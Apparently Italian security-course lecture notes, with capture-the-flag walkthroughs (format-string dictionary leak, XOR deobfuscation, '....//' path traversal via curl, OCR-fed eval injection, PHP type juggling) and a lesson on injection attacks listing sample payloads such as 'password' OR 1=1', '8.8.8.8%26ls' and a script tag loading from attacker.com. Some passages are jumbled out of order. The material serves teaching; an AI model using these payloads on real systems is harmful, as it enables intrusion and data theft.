- Installare Flask *sudo pip install flask*
- Spostarsi all’interno della cartella *app* una volta unzippata la cartella
- Attivare l’environment presente *source env/bin/activate*
- Installare i pacchetti con *pip* inclusi nel file *requirements* *pip install -r requirements.txt*
- Una volta finito di usare il virtualenv, si usa *deactivate* per uscire

Aiuti:

1) If you run the application with python application.py you see a meme telling you are in the wrong path. If you inspect the python code, you can see that the flag is contained inside a virtual environment call. Let’s go to inspect the activation file of the environment, which is contained at “./env/bin/activate”. There, you might find the FLAG.

Attenzione

Potrebbe esserci un errore del tipo:

*Cannot import name Container from collections*

Ciò è dovuto, nel caso si usi Python 3.10, all’uso di un pezzo deprecato all’interno della libreria.

Sarà quindi necessario Python 3.9.

Su Arch Linux si fa così:

- Installare *yay* https://www.lffl.org/2021/01/guida-yay-arch-linux-manjaro.html
- Installare Python 3.9 *yay python39*

Su Ubuntu si fa così: *sudo apt update* *sudo apt install software-properties-common* *sudo add-apt-repository ppa:deadsnakes/ppa* *sudo apt install python3.9*

Installare *pip* in versione 3.9

- *curl https://bootstrap.pypa.io/get-pip.py -o get-pip.py*
- *python3.9 get-pip.py*

Usare i comandi per avviare l’esercizio come segue (in versione 3.9 e attenzione a mettere sempre *-m*) - *python3.9 -m pip install -r requirements.txt*

- *python3.9 application.py*

Soluzione

Ci viene fornito un file "7Z". Per unzipparlo, seguire questi comandi:

- *sudo apt-get install p7zip-full* (se non già presente ovviamente)
- *7za x myfile.tar.7z*
- *tar -xvf myfile.tar*

La flag è contenuta all'interno, quindi dobbiamo guardarlo all'interno. Se decomprimiamo la cartella, otteniamo una cartella chiamata "app". Se ispezioniamo il suo interno, possiamo vedere un file chiamato "application.py", un'applicazione Flask (uno dei pacchetti installati con Pip). Possiamo ad esempio eseguirla; apriamo un terminale e digitiamo: *python application.py*

![Image on page 81, not described yet](images/11330b1fb4f0.webp)

![Image on page 81, not described yet](images/95493618984e.webp)

Anche ispezionando cookie, codice, pagina o qualsiasi altra cosa, non spunta nulla di utile.

Proviamo quindi ad ispezionare il codice Python presente nella cartella.

Come si vede, all’interno dello script *application.py* si trova una ruote che indica una flag che inizia con *encryptCTF*:

La chiamata *getenv* fa capire che nelle stesse cartelle di *env* dovremmo guardare qualcosa relativo ai commenti (il nome dell’esercizio è Slash Slash, quindi //)

Proviamo a dare un’occhiata ai singoli file presenti in questa cartella.

Andiamo a ispezionare il file di attivazione dell'ambiente virtuale, che è contenuto in "./env/bin/activate". L’ultima linea del file ha il seguente pezzo:

![Image on page 81, not described yet](images/118c5c6ed734.webp)

Possiamo decrittare il messaggio sul terminale, scrivendo (rimpicciolito per motivi di spazio, ndr): *echo "ZW5jcnlwdENURntjb21tZW50c18mX2luZGVudGF0aW9uc19tYWtlc19qb2hubnlfYV9nb29kX3Byb2dyYW1tZXJ9Cg==" \| base64 -d*

In output otteniamo:

```
encryptCTF{comments_&_indentations_makes_johnny_a_good_programmer}
```

2) Python: Testo, aiuti e soluzione

Qui la situazione cambia; abbiamo un file Python e dei file Docker, assieme al file di configurazione Dockerfile.

Quindi, per avviare l’esercizio (spostandosi (cd) in preventivo nella cartella che contiene tutto *python*):

- *chmod -R +rx ./*
- In un’altra finestra di terminale (diversa da quella dei successivi comandi) *sudo dockerd* In questo modo, si attiva il daemon di Docker. Deve rimanere aperta questa finestra. (Basta farlo una volta sola, resta attivo dopo)
- *sudo ./docker\_build.sh*
- *sudo ./docker\_run.sh*

Testo - Attenzione (Richiesta versione 3.9 di Python e seguire i passaggi che masochisticamente sono stati riportati) *We are given the following description: “This is my raspberry pi at home. I have some secrets that only me* *can received. Do you want to try?”*

Aiuti:

1) This is a classic example of language vulnerability.

We need to insert an IP and a Port to do something, i.e., reach the flag. In addition, the app contains a source (see the link): if we open it, we can see a Python code. Let’s copy this code in local and try to figure it out what it’s doing.

But first, let’s try to see the output of the program. If we insert random values, and we are going to receive a message that tells that it is mandatory to insert a specific IP and PORT.

So, let’s try to use as an IP 8.8.8.8 and as port 8000. “The flag has been sent”. What does it mean?

Let’s go and analyze the source. First, we need, with patience, to clean the code. After that we can understand the various if-else statements.

Let’s start with the GET function, where three variables are involved:

- IP : the IP that we provide;
- Port: the port that we provide;
- flag : a string containing (?) the flag.

A dictionary called allowed contains a restriction on the IP number, which must be 8.8.8.8

2) You need to exploit the following line:

```
return ("You have chosen IP " + ip + ", but only %(allowed_ip)s will
receive the key\n") % allowed
```

The language vulnerability can be exploited using a smart “dictionary access”

Si avvia l’esercizio facendo le seguenti cose:

- Crearsi un virtualenv *virtualenv project*
- Spostarsi nella cartella project *cd project*
- Attivare l’environment presente *source bin/activate*
- Spostarsi nella cartella *www*
- Eseguire *python3.9 -m pip install flask*
- Eseguire l’applicazione *FLASK\_APP=chall.py python3.9 -m flask run*
- Aprire un browser e andare all’indirizzo: http://127.0.0.1:5000/

Soluzione

Ci viene data questa pagina:

![Image on page 82, not described yet](images/221fef6cb07c.webp)

Dobbiamo inserire un IP e una porta per poter fare qualcosa, cioè raggiungere la flag. Inoltre, l'applicazione contiene un *source* (si veda il link, quello della foto in viola): se lo apriamo, possiamo vedere un codice Python (il file *source.py*). Copiamo questo in locale e cerchiamo di capire cosa sta facendo.

Ma prima proviamo a vedere l'output del programma.

Immettendo un qualsiasi valore, riceveremo il seguente messaggio:

![Image on page 82, not described yet](images/550a34acb763.webp)

Proviamo quindi a utilizzare come IP 8.8.8.8 e come porta una generica, ad esempio 8000.

![Image on page 82, not described yet](images/b5a94a299f2a.webp)

Andiamo ad analizzare il sorgente di *chall.py* (ad esempio con *cat chall.py* per leggerne il contenuto o con un editor di testo):

![Image on page 83, not described yet](images/ce6c4c89f279.webp)

Cominciamo con la funzione GET, in cui sono coinvolte tre variabili:

- IP: l'IP che forniamo;
- Port: la porta che forniamo;
- flag: una stringa contenente (?) la flag.

Un dizionario chiamato *allowed* contiene una restrizione sul numero di IP, che deve essere 8.8.8.8. Il primo IF controlla che IP e Porta non siano vuoti. In caso contrario, si controlla se la porta è un numero: in caso contrario, riceviamo un messaggio di errore.

In base a ciò, si ottiene che:

- IP = 8.8.8.8;
- Porta = numero a piacere

Quando si inserisce questa combinazione corretta, viene aperto un sottoprocesso contenente la flag e inviato all'indirizzo IP e alla porta indicati.

Tuttavia, dobbiamo concentrarci sull'istruzione else generata da un IP sbagliato. Come si può vedere, l'istruzione restituisce due variabili:

- Il nostro valore IP inserito;
- Il valore IP corretto (quello obbligatorio).

Quello che accade è un’interpolazione (cioè, interpretare uno o più segnaposto con % delle stringhe) della stringa non sicura, in quanto viene controllato in chiaro *allowed\_ip*. Si nota da come è stato scritto *allowed\_ip* nel ramo else come poter scrivere la nostra stringa; in questo modo, non verrà controllata. Infatti, questa cosa permette di accedere ai valori del dizionario *allowed* (quello con le graffe); infatti, il segno di % permette anche il mapping posizionale all’interno di questo.

Con un po’ di attenzione, si può notare che la flag viene stampata in corrispondenza di “allowed\_flag”. La stampa utilizza il formato "%(allowed\_flag)s" per stampare il valore contenuto nel dizionario (questo serve a formattarlo come IP).

Usiamo questa informazione per stampare la flag come si vede qui:

![Image on page 83, not described yet](images/e8490f42b298.webp)

La formattazione %(allowed\_flag)s serve a sfruttare il mapping dizionario e quindi a beccare *allowed\_flag* dentro al dizionario.

Questo restituisce un messaggio (come prima), ma questa volta l'IP inserito ci mostra la flag:

*You have choose IP INSA{Y0u\_C@n\_H@v3\_fUN\_W1Th\_pYth0n}, but only 8.8.8.8 will receive the key* In generale, inviando all’host ‘%s’ e qualsiasi intero valido come numero di porta, otteniamo tutto il dizionario ‘allowed’.

Nota di contorno: Python possiede una vulnerabilità sulla funzione *format()* e dell’operatore % su stringhe, dato che inserendo un qualsiasi flag/dato interno, permette di accedere ad altre variabili locali/globali del 83 programma in esecuzione. https://www.geeksforgeeks.org/vulnerability-in-str-format-in-python/

3) Xoring: Testo, aiuti e soluzione

Qui abbiamo una serie di file docker e un file *index.html* con del CSS per un sito web. Non esiste una descrizione. Quindi, per avviare l’esercizio (spostandosi (cd) in preventivo nella cartella che contiene tutto *xoring*):

- *chmod -R +rx ./*
- In un’altra finestra di terminale (diversa da quella dei successivi comandi) *sudo dockerd* In questo modo, si attiva il daemon di Docker. (Basta farlo una volta sola, resta attivo dopo) - *sudo ./docker\_build.sh*
- *sudo ./docker\_run.sh* (Non si chiuda questa finestra una volta avviato)
- Connettersi all’indirizzo http://127.0.0.1:2052/ aprendo un browser

Aiuti:

1) If we try to insert random credentials we receive an error message, as expected. We can study the sources of the page, hoping to find any clue. Inside we can find a file called “script.js”.

However, it’s not clear at all what it is doing. This is a common practice on the web, called javascript obfuscation. Let’s use an online tool to obtain a clearer version.

2) If we use the value admin as a username, the code checks the password that we insert with a specific password (ciphered). However, our inserted password goes first through a function called x, with a value of 6. It seems like an encryption algorithm. Here we have two choices:

1. Hope that this is symmetric encryption;

2. Define a reversing algorithm.

Soluzione

![Image on page 84, not described yet](images/0470da6b6db5.webp)

In questa sfida ci viene chiesto di bypassare l'interfaccia di autenticazione, senza conoscere nessuna informazione sull'utente target. Tuttavia, la descrizione dice che questo non è "essenziale". Quindi, diamo un'occhiata all'applicazione:

Se proviamo a inserire delle credenziali casuali, riceviamo un messaggio di errore, come previsto. Possiamo studiare i sorgenti della pagina, sperando di trovare qualche indizio.

All'interno troviamo un file chiamato "script.js" (tasto destro e sezione Debugger oppure scrivendo http://127.0.0.1:2052/script.js):

![Image on page 84, not described yet](images/5193817d98c5.webp)

Tuttavia, non è affatto chiaro cosa stia facendo. Si tratta di una pratica comune sul web, chiamata offuscamento del JavaScript (Javascript obfuscation).

In parole povere, l'offuscamento del codice è una tecnica utilizzata per trasformare un codice semplice e di facile lettura in una nuova versione deliberatamente difficile da comprendere e da decodificare, sia per gli esseri umani che per le macchine.

L'offuscamento di JavaScript è una serie di trasformazioni del codice che trasformano il codice JS semplice e di facile lettura in una versione modificata estremamente difficile da comprendere e da decodificare. A differenza della crittografia, dove è necessario fornire una password per la decifrazione, nell'offuscamento di JavaScript non esiste una chiave di decifrazione. In effetti, se si cripta JavaScript sul lato client, sarebbe uno sforzo inutile: se avessimo una chiave di decodifica da fornire al browser, questa potrebbe essere compromessa e il codice potrebbe essere facilmente accessibile.

Con l'offuscamento, invece, il browser può accedere, leggere e interpretare il codice JavaScript offuscato con la stessa facilità del codice originale non offuscato. Anche se il codice offuscato ha un aspetto completamente diverso, genererà esattamente lo stesso output nel browser.

![Image on page 85, not described yet](images/2ea5f6045c04.webp)

Usiamo uno strumento online (http://jsnice.org/) per ottenere una versione più chiara.

Come si vede, però, quella che descrivono loro non è la soluzione completa; manca infatti un pezzo, in quanto il codice è ancora in esadecimale completo e parecchio non chiaro.

Io consiglio https://deobfuscate.io/ andando a fare il check su “Rename Hex Identifiers”, in maniera tale da ripulire il codice al completo. In questo modo, si può vedere subito che è in atto una funzione di XOR (da cui il nome dell’esercizio).

```
function x(davesha, jesstin) {
  var quatavious = [];
  var quiriat = "";
  for (z = 1; z <= 255; z++) {
```

*quatavious\[String.fromCharCode(z)\] = z; //indicizza ogni elemento di quatavious a z (z per 255 volte)*

```
  }
  ;
  for (j = z = 0; z < davesha.length; z++) {
    quiriat += String.fromCharCode(quatavious[davesha.substr(z, 1)] ^ quatavious[jesstin.substr(j, 1)]);
//esegue lo XOR delle sottostringhe “davesha” e “jesstin” in quatavious (tutta con z) di lunghezza 1
```

*j = j \< jesstin.length ? j + 1 : 0; //se j è minore di jesstin.length allora vale “j+1” altrimenti “0”*

```
  }
  ;
  return quiriat; //ritorna la stringa quiriat
}
```

*fromCharCode() converte i caratteri Unicode a caratteri* specifica (cifrata). Tuttavia, la nostra password inserita passa prima attraverso una funzione chiamata xx, Se utilizziamo il valore *admin* come nome utente, il codice controlla la password inserita con una password con valore 6. Sembra un algoritmo di crittografia. Abbiamo due possibilità:

1. Sperare che si tratti di una crittografia simmetrica;

2. Definire un algoritmo di inversione.

La prima opzione sembra più veloce, quindi possiamo provarla. L'idea è che, dato che conosciamo la chiave di crittografia (6), se è simmetrica possiamo usare la stessa funzione con la password cifrata. cifrata.

Si vada quindi sulla console da tasto destro scrivendo: *x("\_NeAM+bh\_saaES\_mFlSYYu}nYw\\u001d}", "6")* L'output è: *"iNSA{+ThisWasSimpleYouKnow+}".*

Riferimento altra soluzione (aggiustata e usata perché dà l’idea chiave di ragionamento) https://st98.github.io/diary/posts/2017-04-10-inshack-2017.html

La chiave in effetti dell’esercizio è la coppia di controlli:

```
if(form.id.value=="admin"){if(x(form.pass.value,"6")
Se si sfrutta la vulnerabilità di XOR di usare il valore della stringa _NeAM+bh_saaES_mFlSYYu}nYw\u001d}
```

sulla base del valore 6 (con /0 che rappresenta il valore nullo), convertiamo *encrypted* in UTF-8 da esadecimale (sapendo che la stringa sotto rappresenta il suo valore in esadecimale ed eseguiamo lo XOR diretto con la stringa, sfruttando il fatto che la chiave sia ripetuta essendo simmetrica): *from pwn import \** *from codecs import \** *encrypted =* *bytes.fromhex('7F4E65414D2B62685F73616145535F6D466C535959757D6E59771D7D').decode('utf-8')* *print (xor(encrypted, '6\\0'))*

## Lezione 10: Injection Attacks (Conti)

Gli injection attacks si riferiscono a un'ampia classe di vettori di attacco. In un attacco di tipo injection, un aggressore fornisce input non attendibili a un programma. Questo input viene elaborato da un interprete come parte di un comando o di una query in una maniera anomala. A sua volta, questo altera l'esecuzione del programma.

Le iniezioni sono tra gli attacchi più vecchi e pericolosi rivolti alle applicazioni Web. Possono portare al furto di dati, alla perdita di dati, alla perdita di integrità dei dati, al denial of service e alla compromissione completa del sistema. La ragione principale delle vulnerabilità di iniezione è solitamente l'insufficiente convalida dell'input dell'utente.

Ci sono diversi tipi di attacchi:

![Image on page 87, not described yet](images/089c9e875d21.webp)

1) *Code injection*, l'aggressore inietta codice applicativo scritto nel linguaggio dell'applicazione. Questo codice può essere utilizzato per eseguire comandi del sistema operativo con i privilegi dell'utente che sta eseguendo l'applicazione web. In casi avanzati, l'aggressore può sfruttare ulteriori vulnerabilità di privilege escalation (appropriazione indebita di privilegi d’accesso), che possono portare alla completa compromissione del server Web.

2) *CRLF*, L'aggressore inietta una sequenza inaspettata di caratteri CRLF (Carriage Return and Line Feed), caratteri usati per EOL (fine line). Questa sequenza viene utilizzata per dividere un'intestazione di risposta HTTP e scrivere contenuti arbitrari nel corpo della risposta. In generale, un browser invia una richiesta ad un server, la cui risposta contiene un header di risposta HTTP ed un contenuto (pagina web). I due elementi sono separati con una combinazione di caratteri speciali (i CRLF, appunto); il web server li usa per capire quando il nuovo header HTTP inizia e quando un altro finisce.

Per esempio, l'aggressore inietta i caratteri CRLF nell'input.

Impatto potenziale:

- Iniezione di altri attacchi
- Divulgazione di informazioni

Ad esempio, un server web potrebbe raccogliere i log (*log poisoning*), inserendo anche dei caratteri che confondano i sistemi di analisi.

- *123.123.123.123 - 08:15 - /index.php?page=home*

Se un aggressore è in grado di eseguire l'attacco CRLF, può falsificare il contenuto dei log. contenuto del log

- */index.php?page=home&%0d%0a127.0.0.1 - 08:15-* */index.php?page=home&restrictedaction=edit*

Questo attacco produrrà due voci nel file di log.

Questo capita anche nel caso di HTTP, in cui un attaccante può iniettare alcune sequenze CRLF e modificare l’header e la risposta http; da parte da HTTP, un singolo CRLF separa inizio/fine sugli header, un CRLF doppio separa tutti gli header dal body. In questo modo, modificando ad esempio l’header *Location*, reindirizziamo verso un certo sito.

3) *Cross-site Scripting (XSS)*, sono un tipo di iniezione in cui vengono iniettati script dannosi in siti web altrimenti benigni e affidabili. Gli attacchi XSS si verificano quando un aggressore utilizza un'applicazione Web per inviare codice dannoso, generalmente sotto forma di script lato browser, a un altro utente finale. Le falle che permettono a questi attacchi di avere successo sono piuttosto diffuse e si verificano ovunque un'applicazione web utilizzi l'input di un utente all'interno dell'output che genera senza convalidarlo o codificarlo. Normalmente si tratta di codici JavaScript, eseguiti nel browser della vittima e avvengono quando una vittima visita l’applicazione web. La 87 pagina è il veicolo dell’attacco stesso (es. forum, bacheche di messaggi, pagine web con commenti). Questo può accadere nel caso di siti con recensioni (Amazon-like); essendo il dato inviato come HTML, sapendo che un server può eseguire un certo dato, in particolare per un certo utente, modificando i metadati inviati.

Ad esempio, ad esempio, un browser potrebbe avere una funzione che mostra l'ultimo commento pubblicato, disponibile nel database *print "\<html\>"* *print "\<h1\>Commento più recente\</h1\>"* *print database.latestComment* *print "\</html\>"*

- il presupposto del programmatore è che questo dovrebbe contenere solo testo
- un utente malintenzionato potrebbe iniettare quanto segue: *\<script\>doSomethingEvil();\</script\>*
- Il server fornirà il seguente codice HTML: *\<html\>* *\<h1\>Commento più recente\</h1\>* *\<script\>doSomethingEvil();\</script\>* *\</html\>*
- quando la vittima carica il contenuto, lo script verrà eseguito

Un modo per poter evitare questi attacchi sono dei token sincronizzanti, che si assicurano inviando un dato server side la validità del dato (così, un attaccante non potrà disporre di questa info se non è dentro il server) oppure cookie sicuri (SameSite), che specificano policy di sicurezza.

4) *E-mail header injection,* Diverse pagine web implementano moduli di contatto

Nella maggior parte dei casi, questi moduli di contatto impostano delle intestazioni.

Queste intestazioni vengono interpretate dalla libreria di posta elettronica del server web.

a. trasformati in comandi SMTP risultanti b. elaborati dal server SMTP

Un utente malintenzionato potrebbe essere in grado di introdurre header aggiuntivi nel messaggio 5) *Host header injection*, di solito un server web ospita diverse applicazioni web (anche note come host virtuali), cioè diverse applicazioni web nello stesso IP.

L’host header specifica quale sito web o applicazione web deve elaborare una richiesta HTTP in entrata. L'intestazione dell'host invia la richiesta all'applicazione corretta.

La maggior parte dei server web è configurata per passare l’host header non riconosciuta Al primo host virtuale dell'elenco. È possibile inviare richieste HTTP con intestazioni arbitrarie al primo host virtuale.

Gli header dell'host sono comuni nelle applicazioni PHP.

Ad esempio, un uso non sicuro è il seguente:

- *\<script src="http://\<?php echo \_SERVER\['HOST'\] ?\>/script.js"\>*

Un esempio di iniezione è il seguente:

- *\<script src="http://attacker.com/script.js"\>*

Questo reindirizzerà la vittima a un'applicazione web dannosa.

6) *OS Command injection*, iniezione di comandi del sistema operativo con utenti che eseguono i privilegi dell'applicazione

Ad esempio, un'applicazione PHP può eseguire un comando *ping* (di connessione) a un determinato indirizzo IP *\<?php*

```
$address = $_GET["address"];
$output = shell_exec("ping -n 3 $address");
echo "<pre>$output</pre>";
```

La richiesta viene effettuata tramite una richiesta GET Nome del parametro: indirizzo

Un utente malintenzionato potrebbe richiedere quanto segue, mostrando ping e l'elenco dei file presenti nella directory *http://example.com/ping.php?address=8.8.8.8%26ls*

7) *SQL Injection*, l'aggressore inietta istruzioni SQL che possono leggere o modificare i dati del database. Nel caso di attacchi SQL Injection avanzati, l'aggressore può utilizzare i comandi SQL per scrivere file arbitrari sul server e persino eseguire comandi del sistema operativo. Ciò può portare alla compromissione completa del sistema. Ad esempio, dato un database con credenziali:

*\# Define POST variables* *uname = request.POST\['username'\]* *passwd = request.POST\['password'\]* *\# SQL query vulnerable to SQLi* *sql = “SELECT id FROM users WHERE username=’” + uname + “’ AND* *password=’” + passwd + “’”* *\# Execute the SQL statement* *database.execute(sql)*

La query restituisce sempre True se un utente malintenzionato inietta la seguente password:

- *password' OR 1=1*

Inserisco un link utile a capire i ragionamenti usati per le SQL Injection; ad esempio, si sfruttano le condizioni sempre vere “1=1” oppure il commento ‘ .

Buonissimo link comprensivo: https://www.invicti.com/blog/web-security/sql-injection-cheat-sheet/ Queste vulnerabilità possono essere carpite tramite un RFID (Radio Frequency Identification Access Card). Un attacco può esserci con il Man in the Middle. Un attacco MITM contro un sistema RFID utilizza un dispositivo hardware per catturare e decodificare il segnale RFID tra la carta della vittima e un lettore di carte. Il dispositivo maligno decodifica quindi le informazioni e le trasmette all'aggressore in modo che possa riprodurre il codice e ottenere l'accesso all'edificio. Spesso questo dispositivo hardware è alimentato a batteria e viene semplicemente posizionato sopra il lettore di carte legittimo. Quando un utente passa la propria carta RFID sul lettore, il dispositivo dell'aggressore copia i segnali per un uso successivo da parte di un aggressore e permette che i segnali vadano al lettore in modo che un utente non si insospettisca se una porta sembra improvvisamente inaccessibile.

Un altro esempio di attacco MITM prevede il posizionamento di un piccolo dispositivo hardware in linea con il lettore di schede e il controller, che è responsabile della convalida delle credenziali lette dal lettore di schede. Un controller si collega al server di controllo degli accessi e memorizza una copia delle carte valide nella sua memoria interna.

1. Welcome to fun with flags.

2. Because creating real pwn challs was to mainstream, we decided to focus on the development of our equation solver using OCR.

3. "I have been told that the best crackers in the world can do this under 60 minutes, but unfortunately I need someone who can do this under 60 seconds."

4. I know my contract number is stored somewhere on this interface, but I can't find it and this is the only available page! Please have a look and get this info for me!

1) Flags: Testo, aiuti e soluzione

Testo *\# Description*

*Welcome to fun with flags.*

*Flag is at /flag*

Aiuti:

1) The description says that the flag is at ‘./flag’. However, it seems that the file is not found.

Maybe it is just a wrong path, can you change it?

2) Be careful, there is a sanitization that you need to bypass! \$lang = str\_replace('../', '', \$lang);

Quindi, per avviare l’esercizio (spostandosi (cd) in preventivo nella cartella che contiene tutto *flags*):

- *chmod -R +rx ./*
- *sudo dockerd* (In una finestra di terminale a parte da quella dei comandi successivi; basta farlo una volta e occorre lasciare la finestra aperta)
- *sudo docker-compose up*
- Andare all’indirizzo http://127.0.0.1:1235/

Soluzione

Il sito web stampa il seguente PHP:

![Image on page 90, not described yet](images/01cf57622b9c.webp)

La descrizione dice che la flag si trova in './flag'.

Concentriamoci sulla terza riga: *\$lang = \$\_SERVER\['HTTP\_ACCEPT\_LANGUAGE'\] ?? 'ot';.*

Questo serve per accettare il linguaggio oppure mandare ‘ot’

La variabile *\$lang* è assegnata tramite l'intestazione HTML denominata Accept-Language.

```
Quindi, in base al linguaggio, la stringa viene divisa con $lang = explode(',', $lang)[0];
```

e viene preso il primo token (*explode* rende una stringa come array).

In *\$lang = str\_replace('../', '', \$lang);* c'è una santificazione delle stringhe, dove il pattern '../' all'interno 90 della variabile \$lang viene sostituito con ''. Quindi, il codice tenta di aprire la flag in quello specifico linguaggio.

Per trovare la flag dobbiamo tornare alla directory principale. Come in *bash*, per andare nella cartella padre abbiamo bisogno di digitare '../' ma, per sfuggire al processo di santificazione, possiamo scrivere il seguente '....//'. Quante volte? L’idea è che, essendo un link in Base64, si abbia a che fare con un link multiplo di 4. Sapendo che viene effettuato un escape ogni coppia di “../”, allora, l’idea è di iniettare un link che permetta di accedere a tutto il codice PHP arrivando alla flag, essendo dentro la stessa cartella. Spostandosi in *flag*:

```
curl -H "Accept-Language: ....//....//....//....//flag" http://127.0.0.1:1235/ -
s && echo
```

![Image on page 91, not described yet](images/6fb9e0161957.webp)

Scrivendo *python* sulla console, si inserisca la seguente coppia di comandi:

```
>>> import base64
>>> base64.decodebytes(b"MzVjM190aGlzX2ZsYWdfaXNfdGhlX2JlNXRfZmw0Zwo=")
b'35c3_this_flag_is_the_be5t_fl4g\n'
```

Soluzione alternativa: https://blog.wantedlink.de/?p=10627

2) OCR: Aiuti e soluzione

Quindi, per avviare l’esercizio (spostandosi (cd) in preventivo nella cartella che contiene tutto *ocr*):

- *chmod -R +rx ./*
- In un’altra finestra di terminale (diversa da quella dei successivi comandi) *sudo dockerd* In questo modo, si attiva il daemon di Docker. (Basta farlo una volta sola, resta attivo dopo) - *sudo ./docker\_build.sh*
- *sudo ./docker\_run.sh*
- Aprire un browser e andare all’indirizzo http://127.0.0.1:5000/

Aiuti:

1) You can see the actual python code available.

If you inspect the webpage, you can find that there is a “debug” page at: 127.0.0.1:5000/debug

2) You need to leverage the *eval* function.

What happen if you feed the app with an image containing the following: *ord(x\[0\]) = 0*

Abbiamo la seguente pagina:

![Image on page 92, not described yet](images/92c2e396850e.webp)

Se facciamo clic su "here", vediamo un esempio di equazione. L'APP riceve in input un'immagine un'immagine contenente un'equazione e calcola il risultato. Possiamo ispezionare la pagina web e ottenere subito un’idea:

![Image on page 92, not described yet](images/4d8c45c97127.webp)

cliccabile come *here* si ha un .png di un’equazione 2 + 2 = 4; anche provando a salvarsela come immagine, Di per sé, la pagina non fa molto; il pulsante “Send us your equation” non funziona da solo e dal link selezionarla con *Choose file* e poi schiacciare su *Send us your equation*, non si ha un grande risultato.

![Image on page 92, not described yet](images/a9dfe6cb0531.webp)

Si capisce quindi che l’approccio da seguire deve essere un altro; si nota dal commento nel codice precedente *debug*, segnato però come link (*/debug*); forse si può provare ad entrarci.

Andiamo al link

![Image on page 92, not described yet](images/5130e481ae06.webp)

*http://127.0.0.1:5000/debug* : la pagina contiene il codice sorgente che esegue l'applicazione (in pratica scarica il codice Python del server).

Come si vede a lato, accetta come configurazione un contenuto con una lunghezza massima e, al metodo GET, reindirizza una pagina *index.html*; si nota però che esiste una variabile *x* che apre un file *flag.txt*; direi che ci può interessare.

Il resto del codice, alla POST, non fa altro che fare dei controlli sui file caricati (non ne è stato caricato nessuno oppure file caricato vuoto), poi usa la libreria *pytesseract* per aprire l’immagine di input, convertirla in byte, e formattare il testo aggiungendo un “=” ogni split di riga, rimpiazzando “=” con “==” come padding e con la funziona *sub* ricerca come pattern “===+”, lo rimpiazza con “==” sulla base della stringa *formated\_text*. Successivamente controlla che il testo sia nell’alfabeto, oppure se ci sono delle 92 parentesi, se nel testo ci sono librerie/pezzi di codice specifici o se si abbia una lunghezza troppo lunga.

![Image on page 93, not described yet](images/5cb6c8587f55.webp)

Da tenere d’occhio la successiva funzione *eval* e al blocco di codice che controlla il padding “==” sia presente; se questo capita, considera le due parti come interi e, se uguali, ritorna “Wow, it works!”, altrimenti afferma che non sono uguali. Se non appare il padding, allora chiede di inserire una equazione valida.

![Image on page 93, not described yet](images/1cb0d0e9aff5.webp)

Dobbiamo infatti concentrarci sulla funzione *eval*, che è una funzione ben conosciuta che permette codici simili alle iniezioni. Possiamo considerare un esempio semplice di funzionamento:

*1 + 1 = 3 - 1*

Questi due numeri sono uguali, ottimo. Come si può notare, l’immagine dell’equazione 2 + 2 = 4 non è in Il codice divide i due lati, *(1 + 1, 3 - 1)* e poi esegue ciò che è contenuto all'interno di *(2,2).* effetti a caso; sono due numeri uguali e dice proprio “Wow, it works”.

Viene suggerito di dare un’occhiata al blog: https://medium.com/swlh/hacking-python-applications-5d4cd541b3f1

Si può sfruttare la funzione iniettando informazioni dannose, ad esempio, possiamo creare le seguenti due immagini per dedurre i primi due caratteri della bandiera:

![Image on page 93, not described yet](images/7dd94a84a1bf.webp)

In questo modo si stamperà il valore numerico del carattere 0 nel flag; poiché non sarà uguale a 0, il programma stamperà quel contenuto!

![Image on page 94, not described yet](images/0d6cc954cd86.webp)

Se guardiamo bene il codice, notiamo che bisogna iniettare un testo almeno 14 volte (infatti, la condizione if len(formated\_text) \> 15 fa capire esattamente questo). Qua viene l’idea dal nome OCR (riconoscimento ottico dei caratteri); in poche parole, prendiamo una serie di immagini,

![Image on page 94, not described yet](images/b64c330722fe.webp)

convertite ad intero e aggiungiamo ad “x”, sfruttando la vulnerabilità della funzionalità *eval*).

Dobbiamo solo creare diverse immagini "ad hoc" per tutta la lunghezza della bandiera, testando ogni singolo carattere (si completa anche con un’immagine di test, comunque inutile visto che sortirebbe lo stesso effetto di 2+2=4 visto prima):

![Image on page 94, not described yet](images/847018aef505.webp)

Attenzione che (mi segnalano almeno) le immagini devono essere perfettamente centrate, altrimenti potrebbe far fatica a riconoscere il testo e così attuare l’exploit.

I log di errore come quello di sopra non sono casuali; seguono infatti questa logica a lato.

Riferimento dell’immagine da: https://0fa.ch/writeups/web/2018/04/06/INSHACK2018-ocr.html

Per esempio, inserendo *flag1.png* si ottiene quanto sotto:

![Image on page 94, not described yet](images/e8d60f7a0c3f.webp)

Inserendo uno ad uno i caratteri come sopra e prendendo la corrispondente posizione, otteniamo quindi la

```
flag: INSA{0cr_L0ng}
```

Linko un’interessante soluzione alternativa: https://github.com/augustozanellato/Cybersec2021/tree/master/20211104\_WebInjections/ocr

3) Saltfish: Testo, aiuti e soluzione

Testo "I have been told that the best crackers in the world can do this under 60 minutes but unfortunately I need someone who can do this under 60 seconds." - Gabriel http://127.0.0.1:124 (use ./docker\_run.sh to run the server locally)

Aiuti:

1) You might need a PHP online debugger.

We then need to analyze each *if* statement.

The first block is just assigning the value contained in the GET request parameter “pass” in the variable \$\_. When we call the service and we assign any value to this variable, the block is bypassed.

2) BLOCK2

Here it’s a bit more complex and we need to understand what’s going on.

Two variables are involved:

- \$\_, the password that we provided;
- \$ua: it is given by the parameter HTTP\_USER\_AGENT through the global variable \$\_SERVER.

For example, let’s see how an md5 looks like (I use an online PHP tester); for example, given the following code:

```
$tmp = MD5("a");
   echo $tmp;
```

The result is:

0cc175b9c0f1b6a831c399e269772661

If we try to do the sum with a character, like with the following code:

```
$tmp2 = $tmp + "a";
    echo $tmp2;
```

The result is:

0

Ok, that’s suspicious: this code is full of those things called type juggling.

The comparison is between the addition of the md5 of the password and the first letter of the password with the md5 of the field contained in the user agent. Here we are exploiting odd

PHP’s behaviours, and this comparison returns True on several conditions, e.g., MD5(“a”) + “a” == Md5(“a”) is True.

Quindi, per avviare l’esercizio (spostandosi (cd) in preventivo nella cartella che contiene tutto *saltfish*):

- *chmod -R +rx ./*
- In un’altra finestra di terminale (diversa da quella dei successivi comandi) *sudo dockerd* In questo modo, si attiva il daemon di Docker. (Basta farlo una volta sola, resta attivo dopo) - *sudo ./docker\_build.sh*
- *sudo ./docker\_run.sh*
- Aprire un browser e andare all’indirizzo http://127.0.0.1:124

Il contenuto della pagina web è il seguente: uno script PHP nudo e crudo, senza altri contenuti.

![Image on page 96, not described yet](images/8498fd748168.webp)

Per risolvere questa sfida viene usato un tester PHP online come debugger / tester da parte del team SPRITZ, disponibile al link: http://phptester.net/

